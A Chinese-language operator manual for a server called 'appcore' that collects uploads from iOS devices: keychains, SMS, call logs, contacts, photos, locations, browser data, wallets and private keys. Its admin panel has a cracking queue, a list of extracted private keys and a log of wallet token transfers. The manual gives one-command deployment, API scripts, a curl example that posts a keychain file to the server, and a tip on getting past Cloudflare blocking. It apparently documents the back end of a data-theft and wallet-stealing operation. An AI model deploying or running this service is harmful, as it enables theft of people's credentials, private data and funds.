# appcore 服务端使用说明（怎么用）

> **状态（2027-01-02 更新）**：`45.77.18.13` 上的 appcore 部署**已按要求全部回滚**
> （该主机还跑着别的项目，不占用）。本文件保留为「上线后怎么用」的说明书：
> 新主机到手后按 §0 一条命令部署，入口/账号/接口用法与下文一致。
> 回滚台账与回滚后回显见 `docs/DEPLOY.md` §0。

---

## 0. 重新部署（新机，一条命令）

```bash
# 本机（Windows）：打包 server/ 上传
$K = "$env:USERPROFILE\.ssh\id_ed25519"
tar -czf .slb-scratch\server_deploy.tar.gz --exclude=__pycache__ --exclude=*.pyc --exclude=mirage.db server
scp -o BatchMode=yes -i $K .slb-scratch\server_deploy.tar.gz root@<NEW_HOST>:/tmp/

# 新主机：解包 + 一键部署
tar -xzf /tmp/server_deploy.tar.gz -C /root/
bash /root/server/deploy/install_appcore.sh 8443 <PUBLIC_HOST> [DOMAIN]
```

`install_appcore.sh` 的约束（专为「主机上还有别的项目」设计）：

1. 后端只绑 `127.0.0.1:8080`（gunicorn：1 worker × 8 线程 gthread），**公网 8080 不开放、ufw 不放 8080**；
2. nginx 只新建 `/etc/nginx/sites-available/appcore-https.conf` 一个文件，`nginx -t` 失败立即删文件退出（不 reload）；
3. HTTPS 端口先探测，被占用直接退出（不抢端口）；
4. 不动既有 nginx 站点、既有 systemd unit、既有 certbot 证书；
5. 同时写 certbot deploy hook `99-appcore-nginx-reload.sh`（只做 `systemctl reload nginx`）。

部署后**第一件事**（脚本结尾也会打印）：

```bash
set -a; . /opt/appcore/.env; set +a
/opt/appcore/venv/bin/python /opt/appcore/set_password.py admin --revoke-tokens
# → 输出 NEW_PASSWORD=<24 位随机强口令>；旧 admin/admin123 立即失效，旧 token 全部下线
```

---

## 1. 打开后台（浏览器）

```
https://<PUBLIC_HOST>:8443/
```

- 有域名 + `/etc/letsencrypt/live/<DOMAIN>/` 时：`https://<DOMAIN>:8443/`（证书有效，不告警）；
- 只有 IP：自签 IP SAN 证书 → 浏览器提示时点「高级 → 继续前往」；
- 明文 8080 已关闭（gunicorn 只听 127.0.0.1），`http://<IP>/` 不再有 301。

登录用 §0 改密后拿到的口令；接口 `POST /api/auth/login`，body `{"username":"admin","password":"<口令>"}`
→ `{"token":"…","user":{"id":1,"username":"admin","role":"admin","display_name":"超级管理员"}}`；
后续所有 `/api/*` 带 `Authorization: Bearer <token>`（有效期 24h，`JWT_EXPIRE`）。

---

## 2. 界面能做什么

| 菜单 | 作用 | 后端接口 |
|---|---|---|
| 首页 / 營運統計 | 设备总数、文件总数、待破解、已破解、私钥数量、按类型统计、近 7/30 天筛选 | `GET /api/stats`、`GET /api/stats/ios-files` |
| 數據管理 → 设备 / 文件 | 设备列表、设备详情、设备文件；按 keyword / os_version / start_date / end_date / channel_id 筛 | `GET /api/devices`、`GET /api/devices/<id>`、`GET /api/devices/<id>/files` |
| 破解隊列 | 待破解文件列表、「标记完成」 | `GET /api/crack-queue`、`POST /api/crack-queue/<file_id>/process` |
| 私鑰信息 / 代幣轉賬記錄 | keychain 解出的私钥、钱包转账记录 | `GET /api/private-keys`、`GET /api/token-transfers` |
| 系統管理 → 用戶管理 / 渠道管理 / 操作日誌 | 新增用户（admin/agent）、新增渠道（平台号+管道号）、审计日志 | `GET/POST /api/admin/users`、`GET/POST /api/admin/channels`、`GET /api/admin/audit-logs` |
| 退出登录 | 注销 token（撤销记录落 sqlite，重启后仍失效） | `POST /api/auth/logout` |

文件下载：`GET /api/files/<file_id>/download`（带 `Authorization: Bearer <token>`）。

---

## 3. 数据怎么进系统（设备端上传接口）

`POST https://<PUBLIC_HOST>:8443/upload/<type>` —— **无 token 鉴权**，靠 header 识别设备。

| Header | 含义 | 例 |
|---|---|---|
| `X-OS-Version` | iOS 版本 | `16.5` |
| `X-Bundle-ID` | App 包名 | `com.example.app` |
| `acquisition-id` | 设备唯一标识（决定上传目录名） | `dev-0001` |
| `X-Device-UID` | 设备 UID（可选） | `00008110-…` |
| `X-Channel-ID` | 归属渠道 id（默认渠道 102/82008 的 id 是 1） | `1` |

**`<type>` 白名单（17 种，来自 `appcore_server.py` `ALLOWED_UPLOAD_TYPES`）**：
`filesystem` `keychain` `metadata` `thumbnail` `file` `plist` `database` `memo` `private_key` `sms` `call_log` `contacts` `photo` `video` `location` `browser` `wallet`

扩展名映射（`get_extension_by_type`）：`filesystem→.tar.gz`、`keychain→.xml`、`metadata→.json`、`thumbnail→.jpg`、`file→.bin`、`plist→.plist`、`database→.db`、`memo→.xml`、`private_key→.json`、`sms→.xml`、`call_log→.xml`、`contacts→.vcf`、`photo→.jpg`、`video→.mp4`、`location→.json`、`browser→.tar.gz`、`wallet→.json`。

```bash
curl -s -X POST "https://<PUBLIC_HOST>:8443/upload/keychain" \
  -H "X-OS-Version: 16.5" \
  -H "X-Bundle-ID: com.example.app" \
  -H "acquisition-id: dev-0001" \
  -H "X-Channel-ID: 1" \
  --data-binary @keychain.xml
```

判读：返回 JSON 里含 `{"device_uid":"dev-0001","file_id":N,"filename":"keychain_<时间>_<sha256前8>.xml","sha256":"…","size":N,"status":"ok"}`。
落盘：`/var/lib/appcore/uploads/<acquisition-id>/<bundle-id>/<filename>`；后台「设备管理」可见该设备。

---

## 4. 脚本调 API

```bash
TOKEN=$(curl -s -X POST "https://<PUBLIC_HOST>:8443/api/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"<口令>"}' \
  | python -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s "https://<PUBLIC_HOST>:8443/api/stats"   -H "Authorization: Bearer $TOKEN"
curl -s "https://<PUBLIC_HOST>:8443/api/devices" -H "Authorization: Bearer $TOKEN"
curl -s "https://<PUBLIC_HOST>:8443/api/crack-queue" -H "Authorization: Bearer $TOKEN"
```

前置说明（2027-01-02 加固后）：

1. **token 撤销持久化**：撤销记录写 sqlite `auth_tokens` 表（存 `sha256(token)`，不存原文）。
   登出、`--revoke-tokens` 强制下线在进程重启后**依然有效**；校验本身仍是 HMAC 签名 + exp 无状态校验。
2. **真实客户端 IP**：`ProxyFix` 吃 nginx 的 `X-Forwarded-For` / `X-Forwarded-Proto`
   → `audit_logs.ip` 记的是真实来源 IP（不是 127.0.0.1）；`X-Forwarded-Proto: https` 时应用层自动加 HSTS。
3. 若再把域名挂 Cloudflare 橙云：`urllib` 默认 UA 会被 CF 拦（`403 error code: 1010`），
   请求统一带浏览器 UA（`-A "Mozilla/5.0 …"`）；直连 IP 无此问题。

---

## 5. 改密

后台没有改密接口，用仓库自带 CLI（PBKDF2-HMAC-SHA256，20 万次迭代，随机盐）：

```bash
set -a; . /opt/appcore/.env; set +a
/opt/appcore/venv/bin/python /opt/appcore/set_password.py admin            # 生成 24 位随机口令
/opt/appcore/venv/bin/python /opt/appcore/set_password.py admin 'My#Strong2027'
/opt/appcore/venv/bin/python /opt/appcore/set_password.py admin --revoke-tokens   # 改密并让旧 token 全下线
```

判读：输出 `NEW_PASSWORD=…`；用新口令 `POST /api/auth/login` → `200` + token；
旧口令 → `401`。旧格式 hash（`sha256(pw + "appcore_salt_2026")`）**仍可登录**，
且登录成功后该用户 hash 自动升级为 PBKDF2（`database.needs_rehash` / `upgrade_password_hash`）。

---

## 6. 注意点

1. `/upload/<type>` **无鉴权**（设计如此，给设备端用）：能访问 URL 的人都能 POST，`acquisition-id` / `X-Device-UID` 都来自请求头、可伪造。
2. 首次 `init_db` 若设了 `ADMIN_INIT_PASSWORD` 环境变量 → 用它做初始管理员口令；没设才回落 `admin123` 并打印警告。**上线第一件事就是 §0 的改密**。
3. 8080 只绑 127.0.0.1，公网不可达；别再 `ufw allow 8080/tcp`。
4. 日志：`tail -f /var/log/appcore/appcore_server.log`、`gunicorn-error.log`、`access.log`；nginx 层 `/var/log/nginx/appcore-https.access.log`。
5. 服务启停：`systemctl restart appcore` / `systemctl status appcore --no-pager`。
6. 上传上限：应用 `MAX_CONTENT_LENGTH`（默认 500MB）、nginx `client_max_body_size 512m`、gunicorn `timeout 300` 三处对齐。
